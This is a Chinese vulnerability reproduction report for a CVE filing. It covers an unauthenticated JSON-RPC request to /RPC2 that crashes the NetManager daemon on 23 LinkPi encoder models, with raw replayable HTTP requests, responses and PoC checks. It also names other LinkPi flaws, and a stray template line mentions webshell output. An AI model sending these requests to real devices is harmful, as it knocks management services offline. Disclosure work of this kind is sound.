# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi 20260930 多机型（23/28 机型 PASS，一 ID 一根因）：JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（23/28，均 PASS）**：ahd01, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5v2, enc8, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap` 取自该机型
- **证据**：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `f2f0dd5b4aa21ee42aba46143db8878de5e978918c22e5732b273d78074a0e01`，nonce `RV-fffeef463cf0c12acd3eb186`）；`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`
- **估计严重度**：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）
- **未列入本 ID 的机型（5/28）**：c3531dv200, enc2, enc2v2_hi3531dv200, enc5, enc9（无 Monitor 的 5 个机型；同一 NetManager 空指针根因记录在 `VULN-jsonrpc-null-deref-dos` 名下，去重后未重复计）

## 受影响机型与逐机型证据（23/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | ahd01 | HI3516CV610 | PASS | 2026-12-20T03:36:48Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_7632aa76.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 2 | dec2 | SS626V100 | PASS | 2026-12-20T03:32:59Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_c4eeca5a.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 3 | dp01 | SS524V100 | PASS | 2026-12-20T02:45:14Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_02b4f22f.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 4 | enc1 | HI3520DV400 | PASS | 2026-12-20T03:42:35Z | 82 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_21d6052b.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 5 | enc1pro | SS928V100 | PASS | 2026-12-20T03:16:37Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_c131ce40.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 6 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T03:38:25Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_87c986f1.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 7 | enc1v3 | SS524V100 | PASS | 2026-12-20T03:41:51Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_70b858bd.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 8 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:46Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_47a23baa.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 9 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_e4e7d1e2.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 10 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:24:31Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_99760585.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 11 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T03:08:46Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_d48f9b78.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 12 | enc4s | SS524V100 | PASS | 2026-12-20T03:48:23Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_b6bf5c97.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 13 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_4824c2d8.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 14 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_363a0991.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 15 | enc8 | SS528V100 | PASS | 2026-12-20T02:55:33Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_1eadbf17.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 16 | encs1 | SS524V100 | PASS | 2026-12-20T03:49:41Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_b1f39790.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 17 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:55Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_a3bc471b.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 18 | encsh | HI3521DV100 | PASS | 2026-12-20T03:51:49Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_fdac1b31.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 19 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:33Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_9907ff94.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 20 | mini | HI3516CV610 | PASS | 2026-12-20T03:57:39Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_e63551ad.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 21 | rec1 | SS524V100 | PASS | 2026-12-20T03:50:48Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_844aa5fb.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 22 | uvc2 | SS524V100 | PASS | 2026-12-20T03:52:13Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_46c93ad0.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |
| 23 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 80 | baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_bf35a316.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; net.no_such_function_zz -> HTTP 200 error (known object, no crash); /dashboard.php 302 before and after (nginx/php-fpm unaffected) |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/bin/NetManager`（aarch64 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `libLinkBase.so.1.0.0` 的 `JsonRPCServer::call` 在 method 名未找到对象/方法的分支把结果指针写 0，随后对空指针解引用 → SIGSEGV。
  - nginx `/RPC2` 暴露在 80 端口且不做鉴权。
  - 与 Monitor 入口（`VULN-jsonrpc-null-deref-dos`，`/RPC6`）是同一个 `libLinkBase` 缺陷的两条入口；本条登记 NetManager（`/RPC2`）入口。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未知对象（如 `rpcz_xxxx.no_such_method`）→ `/link/bin/NetManager` 崩溃；之后同一 method 与基线 `net.getState` 请求返回 502。
- 可观察现象（实测）：
  - 基线：`net.getState` → 200 JSON-RPC result（NetManager 注册了 `net` 对象）。
  - 对照：`net.no_such_function_zz` → 200 JSON-RPC result/error（已知对象 + 未知函数不崩）。
  - 触发后：`net.getState` 再请求返回 502（daemon 已崩，容器内没有 app.sh 守护循环）。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `f2f0dd5b4aa21ee42aba46143db8878de5e978918c22e5732b273d78074a0e01`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 init.sh/app.sh 拉起；出厂默认运行 NetManager）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 docker exec 手工按固件方式启动 NetManager（`. /etc/profile; /qemu-aarch64-static /link/bin/NetManager`）。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；真机 `app.sh` 的 `start_monitor` 循环每 3 秒拉起默认程序（含 NetManager）造成的约 3 秒恢复窗口未实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager（等价于真机 init.sh 的 `/link/bin/NetManager &`）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc2v3_20260930 /hostbin/busybox sh -c '. /etc/profile; /qemu-aarch64-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3424 |
| 20 | `POST /RPC2` | 200 | 58 |
| 33 | `GET /dashboard.php` | 302 |  |
| 46 | `POST /RPC2` | 502 | 157 |
| 60 | `POST /RPC2` | 502 | 157 |
| 73 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-fffeef463cf0c12acd3eb186
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-fffeef463cf0c12acd3eb186
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fffeef463cf0c12acd3eb186
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=4a45529374d0058485382ee6966cb447; path=/
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_<hex>.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-fffeef463cf0c12acd3eb186
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_e4e7d1e2.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：验证：再发 `net.getState` → 仍 502（daemon 已退出，没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-fffeef463cf0c12acd3eb186
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 6 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-fffeef463cf0c12acd3eb186
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=5093d2a8c60993ff15716f9b7cc2c09f; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `f2f0dd5b4aa21ee42aba46143db8878de5e978918c22e5732b273d78074a0e01`
- nonce：`RV-fffeef463cf0c12acd3eb186`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57899`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_e4e7d1e2.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端未逐个实测。
- 真机 app.sh start_monitor 每 3 秒拉起 NetManager 的恢复窗口未实测。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同交付 Monitor 入口：`/Users/xuan/SEC/chat/linkpi_enc2v3_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
- 同根因已交付（DP01）：`/Users/xuan/SEC/chat/linkpi_dp01_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
